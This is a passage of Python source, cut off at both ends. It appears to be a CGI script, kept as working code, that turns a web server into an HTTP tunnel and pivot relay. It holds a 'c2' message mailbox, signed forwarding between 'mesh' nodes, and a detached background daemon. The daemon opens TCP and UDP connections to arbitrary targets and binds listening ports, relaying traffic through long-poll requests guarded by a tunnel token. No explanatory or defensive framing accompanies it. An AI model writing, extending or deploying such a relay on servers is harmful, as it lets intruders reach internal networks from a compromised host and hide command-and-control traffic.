                    if not isinstance(item, dict):
                        continue
                    try:
                        mid = int(item.get("id"))
                        ts = int(item.get("ts"))
                    except Exception:
                        continue
                    data = item.get("data")
                    if not isinstance(data, str):
                        continue
                    msgs.append({"id": mid, "ts": ts, "data": data})
    now = int(time.time())
    kept = []
    total = 0
    for item in msgs:
        if now - item["ts"] > MBOX_TTL_SECS:
            continue
        kept.append(item)
        total += (len(item["data"]) * 3) // 4
    while len(kept) > MBOX_MAX_MESSAGES or total > MBOX_MAX_BYTES:
        old = kept.pop(0)
        total -= (len(old["data"]) * 3) // 4
    return next_id, kept

def c2_save(next_id, msgs):
    try:
        with open(MBOX_TMP, "w", encoding="utf-8") as f:
            json.dump({"next": next_id, "messages": msgs}, f, separators=(",", ":"))
            f.flush()
            os.fsync(f.fileno())
        os.replace(MBOX_TMP, MBOX)
        return True
    except OSError:
        return False

def c2_with_lock(fn):
    try:
        with open(MBOX_LOCK, "a+b") as lock_file:
            fcntl.flock(lock_file, fcntl.LOCK_EX)
            try:
                return fn()
            finally:
                fcntl.flock(lock_file, fcntl.LOCK_UN)
    except OSError:
        return None

def do_c2_put():
    data = read_body()
    if not data:
        send_json({"ok": False, "error": "empty message"})
        return
    if len(data) > MBOX_MAX_MESSAGE:
        send_json({"ok": False, "error": "too large"})
        return
    def mutate():
        next_id, msgs = c2_load()
        mid = next_id
        next_id += 1
        msgs.append({
            "id": mid,
            "ts": int(time.time()),
            "data": base64.b64encode(data).decode("ascii"),
        })
        total = sum((len(m["data"]) * 3) // 4 for m in msgs)
        while len(msgs) > MBOX_MAX_MESSAGES or total > MBOX_MAX_BYTES:
            old = msgs.pop(0)
            total -= (len(old["data"]) * 3) // 4
        ok = c2_save(next_id, msgs)
        return {"ok": ok, "id": mid, "count": len(msgs)}
    result = c2_with_lock(mutate)
    if result is None:
        send_json({"ok": False, "error": "lock failed"})
    else:
        send_json(result)

def do_c2_get(params):
    try:
        after = int(params.get("after", ["0"])[0])
    except ValueError:
        after = 0
    after = max(0, after)
    try:
        limit = int(params.get("limit", ["16"])[0])
    except ValueError:
        limit = 16
    limit = max(1, min(64, limit))
    def read_and_prune():
        next_id, msgs = c2_load()
        c2_save(next_id, msgs)
        out = []
        for item in msgs:
            if item["id"] > after:
                out.append({"id": item["id"], "data": item["data"]})
                if len(out) >= limit:
                    break
        return {"ok": True, "messages": out, "next": next_id}
    result = c2_with_lock(read_and_prune)
    if result is None:
        send_json({"ok": False, "error": "lock failed"})
    else:
        send_json(result)

def do_c2_clear():
    def clear():
        next_id, _ = c2_load()
        return {"ok": c2_save(next_id, [])}
    result = c2_with_lock(clear)
    if result is None:
        send_json({"ok": False, "error": "lock failed"})
    else:
        send_json(result)

MESH_NODE_ACTIVE = None

def headers(ctype, status=None):
    hdr = ""
    if status:
        hdr += "Status: " + status + "\r\n"
    hdr += "Content-Type: " + ctype + "\r\nCache-Control: no-store\r\nX-Accel-Buffering: no\r\n"
    if MESH_NODE_ACTIVE:
        hdr += "X-DSW-Mesh-Node: " + MESH_NODE_ACTIVE + "\r\n"
    hdr += "\r\n"
    sys.stdout.buffer.write(hdr.encode("utf-8"))
    sys.stdout.buffer.flush()

def send_json(obj):
    headers("application/json")
    sys.stdout.buffer.write(json.dumps(obj).encode("utf-8"))
    sys.stdout.buffer.flush()

def enc(tid, typ, sid, seq, payload=b""):
    return b"\x01" + bytes((typ, 0, 0)) + tid + struct.pack(">III", sid, seq, len(payload)) + payload

def bind_record(tag, payload):
    if isinstance(payload, str):
        payload = payload.encode("utf-8")
    return bytes((tag,)) + struct.pack(">I", len(payload)) + payload

def format_sockaddr(addr):
    host = str(addr[0])
    port = int(addr[1])
    if ":" in host:
        return "[" + host + "]:" + str(port)
    return host + ":" + str(port)

def read_body():
    try:
        length = int(os.environ.get("CONTENT_LENGTH", "0") or "0")
    except ValueError:
        length = 0
    if length <= 0:
        return b""
    return sys.stdin.buffer.read(length)

def mesh_config():
    node = (os.environ.get("DSW_MESH_NODE") or "").strip()
    cfg_path = (os.environ.get("DSW_MESH_CONFIG") or "").strip()
    if not node or not cfg_path or not os.path.isfile(cfg_path):
        return None
    try:
        with open(cfg_path, "r", encoding="utf-8") as f:
            cfg = json.load(f)
    except Exception:
        return None
    if not isinstance(cfg, dict):
        return None
    secret = cfg.get("secret")
    if not isinstance(secret, str) or not secret:
        return None
    peers = cfg.get("peers")
    return {"node": node, "secret": secret, "peers": peers if isinstance(peers, dict) else {}}

def mesh_fail(node, status, body):
    try:
        hdr = "Status: %d\r\nContent-Type: text/plain\r\nCache-Control: no-store\r\nX-Accel-Buffering: no\r\nX-DSW-Mesh-Node: %s\r\n\r\n" % (status, node)
        sys.stdout.buffer.write(hdr.encode("utf-8"))
        sys.stdout.buffer.write(body.encode("utf-8"))
        sys.stdout.buffer.flush()
    except OSError:
        pass

def mesh_forward(cfg, peer_url, owner, req_uri, method):
    parsed = urlparse(peer_url)
    if parsed.scheme not in ("http", "https") or not parsed.hostname:
        mesh_fail(cfg["node"], 502, "MESH_PEER_UNAVAILABLE")
        return
    scheme = parsed.scheme
    host = parsed.hostname
    try:
        port = parsed.port or (443 if scheme == "https" else 80)
    except ValueError:
        port = 443 if scheme == "https" else 80
    path = parsed.path or "/"
    qs = os.environ.get("QUERY_STRING", "")
    target = path + ("?" + qs if qs else "")
    body = read_body() if method == "POST" else b""
    ts = str(int(time.time()))
    msg = (method + "\n" + target + "\n" + ts + "\n" + cfg["node"]).encode("utf-8")
    sig = hmac.new(cfg["secret"].encode("utf-8"), msg, hashlib.sha256).hexdigest()
    host_header = ("[" + host + "]") if ":" in host else host
    if not ((scheme == "http" and port == 80) or (scheme == "https" and port == 443)):
        host_header += ":" + str(port)
    lines = [
        method + " " + target + " HTTP/1.0",
        "Host: " + host_header,
        "Connection: close",
        "X-DSW-Mesh-Node: " + owner,
        "X-DSW-Mesh-From: " + cfg["node"],
        "X-DSW-Mesh-Ts: " + ts,
        "X-DSW-Mesh-Sig: " + sig,
    ]
    token = os.environ.get("HTTP_X_DSW_TUNNEL_TOKEN", "")
    if token:
        lines.append("X-DSW-Tunnel-Token: " + token)
    ctype = os.environ.get("CONTENT_TYPE", "")
    if ctype:
        lines.append("Content-Type: " + ctype.replace("\r", "").replace("\n", ""))
    lines.append("Content-Length: " + str(len(body)))
    request = ("\r\n".join(lines) + "\r\n\r\n").encode("utf-8") + body
    sock = None
    try:
        sock = socket.create_connection((host, port), timeout=10.0)
        sock.settimeout(30.0)
        if scheme == "https":
            sock = ssl.create_default_context().wrap_socket(sock, server_hostname=host)
        sock.sendall(request)
        buf = b""
        while b"\r\n\r\n" not in buf:
            chunk = sock.recv(4096)
            if not chunk:
                break
            buf += chunk
            if len(buf) > 65536:
                break
        if b"\r\n\r\n" not in buf:
            mesh_fail(cfg["node"], 502, "MESH_PEER_UNAVAILABLE")
            return
        head, rest = buf.split(b"\r\n\r\n", 1)
        hlines = head.split(b"\r\n")
        status = 200
        if hlines and hlines[0].startswith(b"HTTP/"):
            parts = hlines[0].split()
            if len(parts) >= 2 and parts[1].isdigit():
                status = int(parts[1])
        out_headers = []
        chunked = False
        got_owner = False
        for line in hlines[1:]:
            if b":" not in line:
                continue
            name, value = line.split(b":", 1)
            name_s = name.decode("latin-1").strip()
            val_s = value.decode("latin-1").strip()
            lower = name_s.lower()
            if lower == "transfer-encoding" and "chunked" in val_s.lower():
                chunked = True
            if lower in ("connection", "transfer-encoding", "content-length", "keep-alive", "server", "date", "x-powered-by"):
                continue
            if lower == "x-dsw-mesh-node":
                got_owner = True
            out_headers.append((name_s, val_s))
        if not got_owner:
            out_headers.append(("X-DSW-Mesh-Node", owner))
        out = sys.stdout.buffer
        hdr = ""
        if status != 200:
            hdr += "Status: " + str(status) + "\r\n"
        for name, val in out_headers:
            hdr += name + ": " + val + "\r\n"
        hdr += "Cache-Control: no-store\r\nX-Accel-Buffering: no\r\n\r\n"
        out.write(hdr.encode("latin-1", "replace"))
        out.flush()
        if chunked:
            data = rest
            done = False
            while not done:
                while b"\r\n" not in data:
                    chunk = sock.recv(4096)
                    if not chunk:
                        done = True
                        break
                    data += chunk
                if done:
                    break
                line, data = data.split(b"\r\n", 1)
                try:
                    size = int(line.split(b";")[0].strip(), 16)
                except ValueError:
                    break
                if size <= 0:
                    break
                while len(data) < size + 2:
                    chunk = sock.recv(4096)
                    if not chunk:
                        done = True
                        break
                    data += chunk
                if done:
                    break
                piece = data[:size]
                data = data[size + 2:]
                out.write(piece)
                out.flush()
        else:
            if rest:
                out.write(rest)
                out.flush()
            while True:
                chunk = sock.recv(8192)
                if not chunk:
                    break
                out.write(chunk)
                out.flush()
    except (OSError, ValueError):
        mesh_fail(cfg["node"], 502, "MESH_PEER_UNAVAILABLE")
    finally:
        if sock is not None:
            try:
                sock.close()
            except OSError:
                pass

def mesh_dispatch(method):
    global MESH_NODE_ACTIVE
    cfg = mesh_config()
    if cfg is None:
        return False
    qs = os.environ.get("QUERY_STRING", "")
    req_path = os.environ.get("PATH_INFO") or os.environ.get("SCRIPT_NAME") or ""
    req_uri = req_path + ("?" + qs if qs else "")
    from_node = (os.environ.get("HTTP_X_DSW_MESH_FROM") or "").strip()
    if from_node:
        ts = (os.environ.get("HTTP_X_DSW_MESH_TS") or "").strip()
        sig = (os.environ.get("HTTP_X_DSW_MESH_SIG") or "").strip()
        msg = (method + "\n" + req_uri + "\n" + ts + "\n" + from_node).encode("utf-8")
        expect = hmac.new(cfg["secret"].encode("utf-8"), msg, hashlib.sha256).hexdigest()
        if not ts.isdigit() or abs(int(time.time()) - int(ts)) > 300 or not hmac.compare_digest(expect, sig):
            mesh_fail(cfg["node"], 403, "MESH_AUTH_FAIL")
            return True
    owner = (os.environ.get("HTTP_X_DSW_MESH_NODE") or "").strip()
    if owner and owner != cfg["node"]:
        peer = cfg["peers"].get(owner)
        if not isinstance(peer, str) or not peer.strip():
            mesh_fail(cfg["node"], 502, "MESH_PEER_UNAVAILABLE")
            return True
        mesh_forward(cfg, peer.strip(), owner, req_uri, method)
        return True
    MESH_NODE_ACTIVE = cfg["node"]
    return False

def daemon_info():
    try:
        with open(DAEMON, "r", encoding="utf-8") as f:
            info = json.load(f)
    except Exception:
        return None
    if not isinstance(info, dict):
        return None
    try:
        port = int(info.get("port", 0))
        token = str(info.get("token", ""))
    except Exception:
        return None
    if port <= 0 or port > 65535 or not token:
        return None
    return {"port": port, "token": token, "pid": info.get("pid")}

def daemon_probe(info):
    sock = None
    try:
        sock = socket.create_connection(("127.0.0.1", int(info["port"])), timeout=0.3)
        sock.settimeout(1.0)
        sock.sendall(("PING " + info["token"] + "\n").encode("utf-8"))
        line = b""
        while len(line) < 128 and not line.endswith(b"\n"):
            chunk = sock.recv(1)
            if not chunk:
                break
            line += chunk
        return line.strip() == b"PONG"
    except Exception:
        return False
    finally:
        if sock is not None:
            try:
                sock.close()
            except OSError:
                pass

def daemon_ensure():
    lock_file = None
    try:
        lock_file = open(DAEMON_LOCK, "a+b")
        fcntl.flock(lock_file, fcntl.LOCK_EX)
        info = daemon_info()
        if info is not None and daemon_probe(info):
            return {"ok": True, "persistent": True, "fresh": False}
        try:
            os.unlink(DAEMON)
        except OSError:
            pass
        try:
            subprocess.Popen(
                [sys.executable, os.path.abspath(__file__), "daemon", QUEUE],
                stdin=subprocess.DEVNULL,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                start_new_session=True,
                close_fds=True,
            )
        except Exception:
            return {"ok": False, "error": "daemon spawn failed"}
        for _ in range(60):
            time.sleep(0.05)
            info = daemon_info()
            if info is not None and daemon_probe(info):
                return {"ok": True, "persistent": True, "fresh": True}
        return {"ok": False, "error": "daemon start timeout"}
    except OSError:
        return {"ok": False, "error": "lock failed"}
    finally:
        if lock_file is not None:
            try:
                fcntl.flock(lock_file, fcntl.LOCK_UN)
            except OSError:
                pass
            try:
                lock_file.close()
            except OSError:
                pass

def do_pull_daemon(info, cursor, max_ms):
    dsock = None
    try:
        dsock = socket.create_connection(("127.0.0.1", int(info["port"])), timeout=2.0)
        dsock.settimeout(2.0)
        dsock.sendall(("PULL " + info["token"] + " " + str(cursor) + "\n").encode("utf-8"))
        line = b""
        while len(line) < 128 and not line.endswith(b"\n"):
            chunk = dsock.recv(1)
            if not chunk:
                break
            line += chunk
        reply = line.strip()
        if reply in (b"ERR_STALE", b"ERR_AHEAD"):
            headers("text/plain", "409 Conflict")
            sys.stdout.buffer.write(b"DAEMON_CURSOR_ERR")
            sys.stdout.buffer.flush()
            return
        if reply != b"OK":
            headers("text/plain", "503 Service Unavailable")
            sys.stdout.buffer.write(b"DAEMON_UNAVAILABLE")
            sys.stdout.buffer.flush()
            return
    except OSError:
        if dsock is not None:
            try:
                dsock.close()
            except OSError:
                pass
        headers("text/plain", "503 Service Unavailable")
        sys.stdout.buffer.write(b"DAEMON_UNAVAILABLE")
        sys.stdout.buffer.flush()
        return
    try:
        headers("application/octet-stream")
        dsock.setblocking(False)
        deadline = time.monotonic() + max_ms / 1000.0
        out = sys.stdout.buffer
        while time.monotonic() < deadline:
            if os.path.exists(STOP):
                break
            try:
                readable, _, _ = select.select([dsock], [], [], 0.05)
            except (OSError, ValueError):
                break
            if not readable:
                continue
            try:
                chunk = dsock.recv(65536)
            except (BlockingIOError, InterruptedError):
                continue
            except OSError:
                break
            if not chunk:
                break
            try:
                out.write(chunk)
                out.flush()
            except (BrokenPipeError, OSError):
                break
    finally:
        try:
            dsock.close()
        except OSError:
            pass

def do_pull(params):
    try:
        os.unlink(STOP)
    except OSError:
        pass
    try:
        max_ms = int(params.get("max_ms", ["15000"])[0])
    except ValueError:
        max_ms = 15000
    max_ms = max(200, min(30000, max_ms))
    try:
        cursor = int(params.get("cursor", ["0"])[0])
    except ValueError:
        cursor = 0
    cursor = max(0, cursor)
    info = daemon_info()
    if info is not None:
        do_pull_daemon(info, cursor, max_ms)
        return
    do_pull_stateless(params)

def daemon_main(base):
    server = None
    pending = {}
    streams = {}
    puller = None
    pull_need_ok = False
    pull_ok_sent = 0
    pull_sent = 0
    outbox = bytearray()
    out_base = 0
    inbuf = b""
    try:
        server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server.bind(("127.0.0.1", 0))
        server.listen(8)
        server.setblocking(False)
        port = server.getsockname()[1]
        token = os.urandom(16).hex()
        with open(DAEMON_TMP, "w", encoding="utf-8") as f:
            json.dump({"pid": os.getpid(), "port": port, "token": token, "started": int(time.time())}, f, separators=(",", ":"))
        os.chmod(DAEMON_TMP, 0o600)
        os.replace(DAEMON_TMP, DAEMON)
        last_activity = time.monotonic()

        def emit(tid, typ, sid, seq, payload=b""):
            outbox.extend(enc(tid, typ, sid, seq, payload))

        def close_stream_entry(st):
            try:
                st["sock"].close()
            except (OSError, AttributeError):
                pass
            if st.get("bind"):
                for item in st.get("pending", {}).values():
                    try:
                        item["sock"].close()
                    except OSError:
                        pass
                st.get("pending", {}).clear()

        def bind_present(st):
            if not st.get("bind") or not st.get("listening") or st.get("presented") is not None or not st["pending"]:
                return
            cid = next(iter(st["pending"].keys()))
            st["presented"] = cid
            payload = (str(cid) + " " + st["pending"][cid]["peer"]).encode("utf-8")
            st["emit"].extend(bind_record(2, payload))

        def close_puller():
            nonlocal puller, pull_need_ok, pull_ok_sent, pull_sent
            if puller is not None:
                try:
                    puller.close()
                except OSError:
                    pass
            puller = None
            pull_need_ok = False
            pull_ok_sent = 0
            pull_sent = 0

        while True:
            if os.path.exists(DAEMON_STOP):
                break
            now = time.monotonic()
            if now - last_activity > 300 and puller is None and not streams:
                break
            try:
                while True:
                    conn, _ = server.accept()
                    conn.setblocking(False)
                    pending[conn] = bytearray()
                    last_activity = now
            except (BlockingIOError, InterruptedError):
                pass
            except OSError:
                pass
            for conn in list(pending.keys()):
                try:
                    chunk = conn.recv(1024)
                except (BlockingIOError, InterruptedError):
                    continue
                except OSError:
                    chunk = b""
                if not chunk:
                    try:
                        conn.close()
                    except OSError:
                        pass
                    pending.pop(conn, None)
                    continue
                pending[conn].extend(chunk)
                buf = pending[conn]
                nl = buf.find(b"\n")
                if nl < 0:
                    if len(buf) > 256:
                        try:
                            conn.close()
                        except OSError:
                            pass
                        pending.pop(conn, None)
                    continue
                line = bytes(buf[:nl]).decode("utf-8", "replace").strip()
                parts = line.split(" ")
                last_activity = now
                if len(parts) >= 2 and parts[0] == "PING":
                    if hmac.compare_digest(token, parts[1]):
                        try:
                            conn.sendall(b"PONG\n")
                        except OSError:
                            pass
                    try:
                        conn.close()
                    except OSError:
                        pass
                    pending.pop(conn, None)
                    continue
                if len(parts) >= 3 and parts[0] == "PULL" and parts[2].isdigit():
                    if not hmac.compare_digest(token, parts[1]):
                        try:
                            conn.sendall(b"ERR_AUTH\n")
                        except OSError:
                            pass
                        try:
                            conn.close()
                        except OSError:
                            pass
                        pending.pop(conn, None)
                        continue
                    cursor = int(parts[2])
                    end = out_base + len(outbox)
                    if cursor < out_base or cursor > end:
                        try:
                            conn.sendall(b"ERR_STALE\n" if cursor < out_base else b"ERR_AHEAD\n")
                        except OSError:
                            pass
                        try:
                            conn.close()
                        except OSError:
                            pass
                        pending.pop(conn, None)
                        continue
                    cut = cursor - out_base
                    if cut > 0:
                        del outbox[:cut]
                        out_base = cursor
                    close_puller()
                    puller = conn
                    pending.pop(conn, None)
                    conn.setblocking(False)
                    pull_need_ok = True
                    pull_ok_sent = 0
                    pull_sent = 0
                    continue
                try:
                    conn.sendall(b"ERR_BAD\n")
                except OSError:
                    pass
                try:
                    conn.close()
                except OSError:
                    pass
                pending.pop(conn, None)
            try:
                data = q_take()
            except Exception:
                data = b""
            if data:
                last_activity = now
                if inbuf:
                    data = inbuf + data
                    inbuf = b""
                off = 0
                total = len(data)
                while total - off >= 24:
                    if data[off] != 1:
                        off = total
                        break
                    typ = data[off + 1]
                    tid = data[off + 4:off + 12]
                    sid, seq, plen = struct.unpack(">III", data[off + 12:off + 24])
                    if plen > 65536 or off + 24 + plen > total:
                        break
                    payload = data[off + 24:off + 24 + plen]
                    off += 24 + plen
                    if typ == 7:
                        emit(tid, 7, 0, 0)
                        continue
                    if typ == 1:
                        if sid in streams or plen < 4:
                            emit(tid, 6, sid, 0)
                            continue
                        pw = struct.unpack(">I", payload[:4])[0]
                        target = payload[4:].decode("utf-8", "replace").strip()
                        if not target or any(c.isspace() or ord(c) < 32 for c in target):
                            emit(tid, 6, sid, 0)
                            continue
                        if target.startswith("bind:"):
                            spec = target[5:]
                            max_pending = 8
                            candidate_timeout_ms = 30000
                            if "|" in spec:
                                fields = spec.split("|")
                                spec = fields[0]
                                if len(fields) > 1 and fields[1].isdigit():
                                    max_pending = int(fields[1])
                                if len(fields) > 2 and fields[2].isdigit():
                                    candidate_timeout_ms = int(fields[2])
                            max_pending = max(1, min(64, max_pending))
                            candidate_timeout_ms = max(0, candidate_timeout_ms)
                            try:
                                if spec.startswith("["):
                                    bend = spec.index("]")
                                    bhost = spec[1:bend]
                                    bport = int(spec[bend + 2:])
                                else:
                                    bhost, bport_text = spec.rsplit(":", 1)
                                    bport = int(bport_text)
                                if not bhost or bport < 0 or bport > 65535:
                                    raise ValueError()
                                infos = socket.getaddrinfo(
                                    bhost, bport, 0, socket.SOCK_STREAM, 0, socket.AI_PASSIVE
                                )
                                if not infos:
                                    raise OSError("no bind address")
                                bfamily, _, _, _, bsockaddr = infos[0]
                                srv = socket.socket(bfamily, socket.SOCK_STREAM)
                                srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
                                srv.bind(bsockaddr)
                                srv.listen(max(8, max_pending))
                                srv.setblocking(False)
                            except (OSError, ValueError):
                                emit(tid, 6, sid, 0)
                                continue
                            bound = srv.getsockname()
                            bound_host = str(bound[0])
                            if bound_host in ("0.0.0.0", "::", ""):
                                try:
                                    guess = socket.gethostbyname(socket.gethostname())
                                    bound_host = guess if guess and guess != "0.0.0.0" else "127.0.0.1"
                                except OSError:
                                    bound_host = "127.0.0.1"
                            streams[sid] = {
                                "sock": srv, "bind": True, "listening": True, "udp": False,
                                "tid": tid, "seq": 0, "send_window": pw,
                                "recv_window": INIT_WIN, "acked": 0, "out": bytearray(),
                                "emit": bytearray(), "client_fin": False,
                                "target_fin": False, "shut": False, "pending": {},
                                "presented": None, "next_cid": 1,
                                "max_pending": max_pending,
                                "candidate_timeout_ms": candidate_timeout_ms,
                                "bind_ctrl": bytearray(),
                            }
                            emit(tid, 2, sid, 0, struct.pack(">I", INIT_WIN))
                            streams[sid]["emit"].extend(
                                bind_record(1, format_sockaddr((bound_host, bound[1])))
                            )
                            continue
                        udp_stream = target.startswith("udp:")
                        conn_target = target[4:] if udp_stream else target
                        try:
                            if conn_target.startswith("["):
                                end = conn_target.index("]")
                                host = conn_target[1:end]
                                port = int(conn_target[end + 2:])
                            else:
                                host, port_text = conn_target.rsplit(":", 1)
                                port = int(port_text)
                            if not host or port <= 0 or port > 65535:
                                raise ValueError()
                            if udp_stream:
                                infos = socket.getaddrinfo(host, port, 0, socket.SOCK_DGRAM)
                                if not infos:
                                    raise OSError("no udp address")
                                family, _, _, _, sockaddr = infos[0]
                                sock = socket.socket(family, socket.SOCK_DGRAM)
                                sock.connect(sockaddr)
                                sock.setblocking(False)
                            else:
                                sock = socket.create_connection((host, port), timeout=5.0)
                                sock.setblocking(False)
                        except (OSError, ValueError):
                            emit(tid, 6, sid, 0)
                            continue
                        if udp_stream:
                            streams[sid] = {
                                "sock": sock, "tid": tid, "seq": 0, "send_window": pw,
                                "recv_window": INIT_WIN, "acked": 0, "out": bytearray(),
                                "client_fin": False, "target_fin": False, "shut": False,
                                "udp": True, "inbuf": bytearray(), "emit": bytearray(),
                            }
                        else:
                            streams[sid] = {
                                "sock": sock, "tid": tid, "seq": 0, "send_window": pw,
                                "recv_window": INIT_WIN, "acked": 0, "out": bytearray(),
                                "client_fin": False, "target_fin": False, "shut": False,
                                "udp": False,
                            }
                        emit(tid, 2, sid, 0, struct.pack(">I", INIT_WIN))
                        continue
                    st = streams.get(sid)
                    if st is None:
                        continue
                    if typ == 3:
                        if st.get("bind") and st.get("listening"):
                            st["bind_ctrl"].extend(payload)
                            reset_stream = False
                            while len(st["bind_ctrl"]) >= 5:
                                tag = st["bind_ctrl"][0]
                                clen = struct.unpack(">I", bytes(st["bind_ctrl"][1:5]))[0]
                                if clen > 1024:
                                    reset_stream = True
                                    break
                                if len(st["bind_ctrl"]) < 5 + clen:
                                    break
                                ctrl = bytes(st["bind_ctrl"][5:5 + clen])
                                del st["bind_ctrl"][:5 + clen]
                                if tag == 1 and clen == 4:
                                    cid = struct.unpack(">I", ctrl)[0]
                                    entry = st["pending"].get(cid)
                                    if entry is None:
                                        reset_stream = True
                                        break
                                    for other_cid, item in list(st["pending"].items()):
                                        if other_cid != cid:
                                            try:
                                                item["sock"].close()
                                            except OSError:
                                                pass
                                    st["pending"].clear()
                                    st["presented"] = None
                                    try:
                                        st["sock"].close()
                                    except OSError:
                                        pass
                                    st["sock"] = entry["sock"]
                                    st["listening"] = False
                                    st["target_fin"] = False
                                    if st["bind_ctrl"]:
                                        st["out"].extend(st["bind_ctrl"])
                                        st["bind_ctrl"].clear()
                                    last_activity = now
                                    break
                                elif tag == 2 and clen == 4:
                                    cid = struct.unpack(">I", ctrl)[0]
                                    if st["presented"] == cid:
                                        st["presented"] = None
                                    item = st["pending"].pop(cid, None)
                                    if item is not None:
                                        try:
                                            item["sock"].close()
                                        except OSError:
                                            pass
                                    bind_present(st)
                                    last_activity = now
                                else:
                                    reset_stream = True
                                    break
                            if reset_stream:
                                emit(st["tid"], 6, sid, 0)
                                close_stream_entry(st)
                                del streams[sid]
                        elif st.get("bind"):
                            st["out"].extend(payload)
                        elif st["udp"]:
                            st["inbuf"].extend(payload)
                            bad_udp = False
                            while len(st["inbuf"]) >= 4:
                                ulen = struct.unpack(">I", bytes(st["inbuf"][:4]))[0]
                                if ulen > 65507:
                                    bad_udp = True
                                    break
                                if len(st["inbuf"]) < 4 + ulen:
                                    break
                                dgram = bytes(st["inbuf"][4:4 + ulen])
                                del st["inbuf"][:4 + ulen]
                                try:
                                    st["sock"].send(dgram)
                                except (BlockingIOError, InterruptedError):
                                    pass
                                except OSError:
                                    bad_udp = True
                                    break
                            if bad_udp:
                                emit(st["tid"], 6, sid, 0)
                                try:
                                    st["sock"].close()
                                except OSError:
                                    pass
                                del streams[sid]
                        else:
                            st["recv_window"] -= plen
                            st["out"].extend(payload)
                    elif typ == 4 and plen == 4:
                        st["send_window"] += struct.unpack(">I", payload)[0]
                    elif typ == 5:
                        st["client_fin"] = True
                    elif typ == 6:
                        close_stream_entry(st)
                        del streams[sid]
                if off < total:
                    inbuf = data[off:]
                else:
                    inbuf = b""
            now_mono = time.monotonic()
            for sid in list(streams.keys()):
                st = streams.get(sid)
                if st is None or not st.get("bind") or not st.get("listening"):
                    continue
                limit_ms = st.get("candidate_timeout_ms", 0)
                if limit_ms <= 0:
                    continue
                pruned = False
                for cid in list(st["pending"].keys()):
                    if (now_mono - st["pending"][cid]["at"]) * 1000.0 >= limit_ms:
                        item = st["pending"].pop(cid)
                        try:
                            item["sock"].close()
                        except OSError:
                            pass
                        if st["presented"] == cid:
                            st["presented"] = None
                        pruned = True
                if pruned:
                    bind_present(st)
                    last_activity = now
            read_list = []
            for sid in list(streams.keys()):
                st = streams.get(sid)
                if st is None:
                    continue
                if st["udp"]:
                    if st["send_window"] > 0 and len(st["emit"]) < 262144:
                        read_list.append(sid)
                    continue
                if st.get("bind") and st.get("listening"):
                    if len(st["pending"]) < st["max_pending"]:
                        read_list.append(sid)
                    continue
                if st["out"]:
                    try:
                        sent = st["sock"].send(st["out"])
                        if sent > 0:
                            last_activity = now
                            del st["out"][:sent]
                            st["acked"] += sent
                            if st["acked"] >= INIT_WIN // 2:
                                delta = st["acked"]
                                st["acked"] = 0
                                st["recv_window"] += delta
                                emit(st["tid"], 4, sid, 0, struct.pack(">I", delta))
                    except (BlockingIOError, InterruptedError):
                        pass
                    except OSError:
                        emit(st["tid"], 6, sid, 0)
                        close_stream_entry(st)
                        del streams[sid]
                        continue
                if st["client_fin"] and not st["out"] and not st["shut"]:
                    try:
                        st["sock"].shutdown(socket.SHUT_WR)
                    except OSError:
                        pass
                    st["shut"] = True
                if not st["target_fin"] and st["send_window"] > 0:
                    read_list.append(sid)
            if read_list:
                socks = [streams[sid]["sock"] for sid in read_list]
                try:
                    readable, _, _ = select.select(socks, [], [], 0.01)
                except (OSError, ValueError):
                    readable = []
                for sid in read_list:
                    if sid not in streams:
                        continue
                    st = streams[sid]
                    if st["sock"] not in readable:
                        continue
                    if st.get("bind") and st.get("listening"):
                        accepted_any = False
                        bad_accept = False
                        while len(st["pending"]) < st["max_pending"]:
                            try:
                                conn, addr = st["sock"].accept()
                            except (BlockingIOError, InterruptedError):
                                break
                            except OSError:
                                bad_accept = True
                                break
                            conn.setblocking(False)
                            cid = st["next_cid"]
                            st["next_cid"] += 1
                            st["pending"][cid] = {
                                "sock": conn, "peer": format_sockaddr(addr),
                                "at": time.monotonic(),
                            }
                            accepted_any = True
                        if bad_accept:
                            emit(st["tid"], 6, sid, 0)
                            close_stream_entry(st)
                            del streams[sid]
                        elif accepted_any:
                            bind_present(st)
                            last_activity = now
                        continue
                    if st["udp"]:
                        try:
                            dgram = st["sock"].recv(65536)
                        except (BlockingIOError, InterruptedError):
                            continue
                        except OSError:
                            emit(st["tid"], 6, sid, 0)
                            try:
                                st["sock"].close()
                            except OSError:
                                pass
                            del streams[sid]
                            continue
                        if dgram:
                            last_activity = now
                            st["emit"].extend(struct.pack(">I", len(dgram)))
                            st["emit"].extend(dgram)
                        continue
                    try:
                        want = int(min(MAX_FRAME, st["send_window"]))
                        chunk = st["sock"].recv(want)
                    except (BlockingIOError, InterruptedError):
                        continue
                    except OSError:
                        emit(st["tid"], 6, sid, 0)
                        close_stream_entry(st)
                        del streams[sid]
                        continue
                    if chunk == b"":
                        emit(st["tid"], 5, sid, st["seq"])
                        st["seq"] += 1
                        st["target_fin"] = True
                    elif chunk:
                        last_activity = now
                        if st.get("bind"):
                            st["emit"].extend(chunk)
                        else:
                            st["send_window"] -= len(chunk)
                            emit(st["tid"], 3, sid, st["seq"], chunk)
                            st["seq"] += 1
            else:
                time.sleep(0.01)
            for sid in list(streams.keys()):
                st = streams.get(sid)
                if st is None or not (st.get("udp") or st.get("bind")):
                    continue
                while st["send_window"] > 0 and st["emit"]:
                    take = int(min(MAX_FRAME, st["send_window"], len(st["emit"])))
                    chunk = bytes(st["emit"][:take])
                    del st["emit"][:take]
                    st["send_window"] -= take
                    emit(st["tid"], 3, sid, st["seq"], chunk)
                    st["seq"] += 1
            for sid in [k for k, v in streams.items() if v["target_fin"] and v["client_fin"] and not v["out"]]:
                close_stream_entry(streams[sid])
                del streams[sid]
            if puller is not None:
                try:
                    readable, _, _ = select.select([puller], [], [], 0)
                    if readable:
                        probe = puller.recv(1024)
                        if probe == b"":
                            close_puller()
                except (BlockingIOError, InterruptedError, ValueError):
                    pass
                except OSError:
                    close_puller()
                if puller is not None:
                    try:
                        if pull_need_ok:
                            sent = puller.send(b"OK\n"[pull_ok_sent:])
                            if sent > 0:
                                pull_ok_sent += sent
                                if pull_ok_sent >= 3:
                                    pull_need_ok = False
                                    pull_ok_sent = 0
                        if not pull_need_ok and pull_sent < len(outbox):
                            sent = puller.send(outbox[pull_sent:])
                            if sent > 0:
                                last_activity = now
                                pull_sent += sent
                    except (BlockingIOError, InterruptedError):
                        pass
                    except OSError:
                        close_puller()
    finally:
        close_puller()
        for conn in list(pending.keys()):
            try:
                conn.close()
            except OSError:
